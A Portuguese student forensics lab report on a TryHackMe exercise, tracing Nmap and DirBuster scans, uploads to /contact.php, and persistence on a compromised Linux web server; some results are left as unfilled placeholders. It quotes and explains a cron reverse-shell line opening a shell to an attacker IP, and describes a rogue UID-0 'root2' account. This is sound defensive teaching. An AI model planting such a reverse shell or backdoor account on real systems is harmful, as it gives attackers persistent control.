# Laboratório 1: Auditoria de Logs e Forense em Servidores Linux

Servidor web da ACME Web Design (TryHackMe, sala *Linux Server Forensics*, tarefas 1 a 5). Todas as horas estão em UTC (`+0000`).

## 1. Resumo

A 20 de abril de 2021, o IP `192.168.56.24` fez o reconhecimento do servidor web da ACME Web Design, primeiro com o Nmap (às 09:53:46) e depois com o DirBuster, que encontrou um aviso esquecido a dizer que a página de contactos não tem nenhuma validação. A seguir, o mesmo IP enviou ficheiros (POST) pela página `/contact.php`, que aceita anexos. No servidor ficaram duas portas das traseiras: uma tarefa no cron que, todos os minutos, liga uma shell ao IP `192.168.56.206` (porta `1234`), e uma conta falsa, a `root2`, com UID 0, ou seja, com os mesmos poderes do root. O servidor deve ser considerado comprometido: o atacante pode ter controlo total sobre ele.

## 2. Provas

> **Nota:** neste servidor o `access.log` está vazio (0 bytes) e os registos do ataque estão no `access.log.1`. Por isso, todos os comandos usam o `access.log.1` e `grep -a` (tratar o ficheiro como texto).

### Parte 1: Quem bateu à porta (Tarefa 2)

#### 1.1 Que livros de registos existem?

**Comando:**
```bash
cd /var/log/apache2
ls -la
```

**Resultado:**
```
-rw-r----- 1 root adm       0 Nov 30 19:54 access.log
-rw-r----- 1 root adm 1369411 Apr 20  2021 access.log.1
```

![Lista da pasta /var/log/apache2](img/1-1-ls-apache.png)

**Leitura:** O `access.log` tem 0 bytes: está vazio, porque é o livro de visitas de hoje. O `access.log.1` tem cerca de 1,3 MB e é de 20 de abril de 2021: é nele que está o ataque. Por isso, daqui para a frente uso sempre o `access.log.1`.

#### 1.2 Que cartões de visita (User-Agent) aparecem?

**Comando:**
```bash
cut -d'"' -f6 access.log.1 | sort | uniq -c | sort -rn
```

**Resultado:**
```
   7310 DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)
     24 Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)
     19 curl/7.74.0
     11 Apache/2.4.29 (Ubuntu) (internal dummy connection)
```

![User-Agents no access.log.1](img/1-2-user-agents.png)

**Leitura:** Duas ferramentas de ataque denunciam-se pelo nome: o **DirBuster** (7310 pedidos), que procura pastas e páginas escondidas, e o **Nmap** (24 pedidos), que faz o reconhecimento do servidor. O `curl` (19 pedidos) também não é um browser, e o `Apache ... (internal dummy connection)` são ligações internas do próprio Apache. As restantes linhas (não mostradas) são browsers normais: Firefox, Chrome e Safari.

#### 1.3 Que IP usou essas ferramentas e a que horas começou?

**Comando:**
```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f1,4 | head -3
```

**Resultado:**
```
192.168.56.24 [20/Apr/2021:09:53:46
192.168.56.24 [20/Apr/2021:09:53:46
192.168.56.24 [20/Apr/2021:09:53:46
```

![IP e hora do Nmap](img/1-3-nmap-ip-hora.png)

**Leitura:** O Nmap veio do IP **192.168.56.24** e começou a 20/04/2021 às **09:53:46** (UTC).

**Comando (DirBuster):**
```bash
grep -a "DirBuster" access.log.1 | cut -d' ' -f1,4 | head -3
```

**Resultado:**
```
⚠️ PREENCHER: colar aqui as 3 linhas do terminal
```

![Pedidos do DirBuster](img/1-3-dirbuster.png)

**Leitura:** O DirBuster veio do mesmo IP, **192.168.56.24**. Nos pedidos que consultei aparecem pedidos `HEAD` a `20/Apr/2021:09:55:39`, quase todos com resposta 404, porque o DirBuster testa milhares de nomes de páginas. ⚠️ PREENCHER: confirmar a hora do 1.º pedido com o comando acima.

#### 1.4 Que caminho estranho pediu o Nmap?

**Comando:**
```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f7 | sort -u
```

**Resultado:**
```
/
/evox/about
/favicon.ico
/.git/HEAD
/HNAP1
/nmaplowercheck1618912425
/robots.txt
/sdk
```

![Caminhos pedidos pelo Nmap](img/1-4-nmap-caminhos.png)

**Leitura:** O caminho estranho é `/nmaplowercheck1618912425`: é um pedido de teste do próprio Nmap, por isso é a sua assinatura. O número no fim é uma data em formato Unix (20/04/2021 09:53:45 UTC), quase igual à hora a que o Nmap aparece no log (09:53:46). Os outros (`/.git/HEAD`, `/HNAP1`, `/sdk`, `/evox/about`) também são sondagens à procura de coisas expostas.

### Parte 2: Por onde entrou (Tarefa 3)

#### 2.1 Que página deixa enviar ficheiros?

**Comando:** abrir `http://<IP_DA_MÁQUINA>/contact.php` no browser da AttackBox.

**Resultado:** página "Contact us" com os campos *First Name*, *Last Name*, *Email*, *Message* e **Attachment (Optional)** com o botão *Browse*.

![Página /contact.php com o campo de anexo](img/2-1-contact-php.png)

**Leitura:** A página que deixa enviar ficheiros é a **`/contact.php`**.

#### 2.2 Quem enviou dados para essa página?

**Comando:**
```bash
grep -a "POST" access.log.1 | cut -d' ' -f1,4,6,7,9
```

**Resultado:**
```
192.168.56.24 [20/Apr/2021:09:53:46 "POST / 200
192.168.56.24 [20/Apr/2021:09:53:46 "POST /sdk 404
192.168.56.24 [20/Apr/2021:09:57:40 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:45 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:53 "POST /contact.php 200
```

![POST no access.log.1](img/2-2-post.png)

**Leitura:** O IP **192.168.56.24** (o mesmo do scanner) enviou 3 POST a `/contact.php`, todos com resposta 200 (correu bem), às 09:57:40, 09:59:45 e 09:59:53. Os dois POST das 09:53:46 (a `/` e a `/sdk`) parecem ser do Nmap, no reconhecimento.

#### 2.3 Que páginas escondidas existem e o que diz o documento esquecido?

**Comando:**
```bash
grep -ai "dirbuster" access.log.1 | grep '" 200 ' | cut -d' ' -f7 | sort -u
curl http://127.0.0.1/resources/development/2021/docs/SECURITY.md
```

**Resultado:** (só as linhas que interessam)
```
/contact.php
/resources/development/2021/docs/SECURITY.md

we have to really got to sort out the contact page theres **NO** validation whatsoever.I can't belive we haven't been hacked yet - Fred.
```

![Páginas com resposta 200](img/2-3-paginas-200.png)

![Conteúdo do SECURITY.md](img/2-3-security-md.png)

**Leitura:** O DirBuster encontrou páginas escondidas que existem (200). A que interessa é o `SECURITY.md`, um aviso esquecido no servidor e **assinado pelo Fred**. Diz que na página de contactos não há nenhuma validação (*"NO validation whatsoever"*) e que nem acredita que ainda não tenham sido atacados. A falha é dupla: o formulário de contactos aceita o que lhe enviam, incluindo ficheiros, sem os verificar; e um aviso que devia ser interno estava acessível a qualquer pessoa pelo endereço.

#### 2.4 Outros visitantes que não são browsers

**Comando:**
```bash
grep -a "curl" access.log.1 | cut -d' ' -f1,4 | head -3
```

**Resultado:**
```
⚠️ PREENCHER: colar aqui as 3 linhas do terminal
```

**Leitura:** Além do Nmap e do DirBuster, o outro visitante que não é um browser é o `curl/7.74.0` (19 pedidos, ver 1.2). ⚠️ PREENCHER: indicar o IP e a hora do 1.º pedido.

### Parte 3: Como ficou lá dentro (Tarefa 4)

#### 3.1 Que linha do cron não devia lá estar?

**Comando:**
```bash
grep -v '^#' /etc/crontab
```

**Resultado:** (só a linha suspeita; as outras são as tarefas normais do sistema)
```
* * * * * root2 sh -i >& /dev/tcp/192.168.56.206/1234 0>&1
```

![Crontab com a linha da root2](img/3-1-crontab.png)

**Leitura:** Num Ubuntu normal (aquecimento 0.7) o crontab só tem as tarefas do sistema: as linhas com `root` e `run-parts` (hourly, daily, weekly e monthly). A que não devia lá estar é a última, que usa a conta `root2`.

#### 3.2 Explicação da linha, por palavras minhas

- **Frequência:** corre **todos os minutos** (`* * * * *`: todos os minutos de todas as horas e dias).
- **Conta:** `root2`, uma conta falsa com UID 0, que tem os poderes do root.
- **Comando e opção:** `sh -i` abre uma shell (linha de comandos); a opção `-i` quer dizer *interativa*. O `>&` manda tudo o que a shell escreve para `/dev/tcp/192.168.56.206/1234`, que não é um ficheiro mas uma ligação de rede, e o `0>&1` faz o contrário: o que o atacante escrever do outro lado entra como comandos.
- **Destino:** IP **192.168.56.206**, porta **1234**.

É uma *reverse shell*: de minuto a minuto o servidor "telefona" ao atacante e abre-lhe a porta, e se a ligação cair volta a ser feita no minuto seguinte. É a persistência, a porta das traseiras que deixa o atacante voltar. Este IP (`.206`) não é o do scanner (`.24`), por isso o atacante pode estar a usar mais do que uma máquina.

### Parte 4: Quem é o dono falso (Tarefa 5)

#### 4.1 Conta com a chave mestra (UID 0)

**Comando:**
```bash
awk -F: '$3 == 0' /etc/passwd
```

**Resultado:** (hash mascarado)
```
root:x:0:0:root:/root:/bin/bash
root2:***:0:0:root:/root:/bin/bash
```

![Contas com UID 0 (hash mascarado)](img/4-1-uid0-mascarado.png)

**Leitura:** Há duas contas com UID 0: o `root` (normal) e o **`root2`** (falso). No aquecimento (0.7) só havia o root, por isso a `root2` é a conta a mais.

#### 4.2 Porque é que esta conta é tão perigosa?

A `root2` tem nome diferente, mas UID 0 e GID 0: para o sistema é o root (a chave mestra do prédio), com a mesma pasta `/root` e a mesma shell. Passa despercebida porque o nome parece o do root.

O 2.º campo devia ser um `x`, que quer dizer "a palavra-passe está guardada no `/etc/shadow`", um ficheiro que só o root lê. Aqui o campo tem o hash da palavra-passe escrito diretamente no `/etc/passwd`, que qualquer utilizador pode ler. Assim, qualquer pessoa na máquina pode copiar o hash e tentar descobrir a palavra-passe fora do servidor.

## 3. Linha temporal

Todas as horas são de 20/04/2021 (UTC). Todos os comandos usam o `access.log.1`.

| Hora (UTC) | IP | O que aconteceu | Prova (ficheiro e comando) |
|---|---|---|---|
| 09:53:46 | 192.168.56.24 | Reconhecimento com Nmap (inclui o pedido `/nmaplowercheck1618912425`) | `access.log.1` · `grep -a "Nmap" access.log.1 \| cut -d' ' -f1,4 \| head -3` |
| 09:55:39 ⚠️ confirmar o 1.º | 192.168.56.24 | Reconhecimento com DirBuster (7310 pedidos; encontra o `SECURITY.md`) | `access.log.1` · `grep -ai "dirbuster" access.log.1 \| grep '" 200 ' \| cut -d' ' -f7 \| sort -u` |
| 09:57:40 | 192.168.56.24 | 1.º envio (POST) a `/contact.php`, resposta 200 | `access.log.1` · `grep -a "POST" access.log.1 \| cut -d' ' -f1,4,6,7,9` |
| 09:59:45 | 192.168.56.24 | 2.º envio (POST) a `/contact.php`, resposta 200 | `access.log.1` · `grep -a "POST" access.log.1 \| cut -d' ' -f1,4,6,7,9` |
| 09:59:53 | 192.168.56.24 | 3.º envio (POST) a `/contact.php`, resposta 200 | `access.log.1` · `grep -a "POST" access.log.1 \| cut -d' ' -f1,4,6,7,9` |
| ⚠️ PREENCHER | ⚠️ PREENCHER | Visitante `curl/7.74.0` (não é um browser) | `access.log.1` · `grep -a "curl" access.log.1 \| cut -d' ' -f1,4 \| head -3` |
| Depois da entrada (hora não registada) | destino 192.168.56.206:1234 | Linha no cron: reverse shell todos os minutos, com a conta `root2` | `/etc/crontab` · `grep -v '^#' /etc/crontab` |
| Depois da entrada (hora não registada) | - | Conta falsa `root2` com UID 0 e o hash no `/etc/passwd` | `/etc/passwd` · `awk -F: '$3 == 0' /etc/passwd` |

## 4. Recomendações

1. **Proteger o formulário de contactos (`/contact.php`).** Validar o que se envia (tipo, extensão e tamanho), guardar os anexos fora da pasta do site e sem permissão de execução, ou retirar o campo de anexo se não for preciso. Foi a falha que o aviso do Fred já descrevia.
2. **Limpar e fechar a porta.** Remover a linha do cron e a conta `root2`, trocar todas as palavras-passe, tirar o `SECURITY.md` do site público (avisos internos não devem estar acessíveis por URL) e bloquear na firewall os IPs `192.168.56.24` e `192.168.56.206`, e as ligações de saída para a porta `1234`.
3. **Detetar mais cedo.** Vigiar os logs (User-Agents como Nmap e DirBuster, muitos pedidos 404 seguidos), criar alertas para contas novas com UID 0 e para alterações ao `/etc/crontab`, e enviar os logs para outro servidor, para o atacante não os poder apagar.
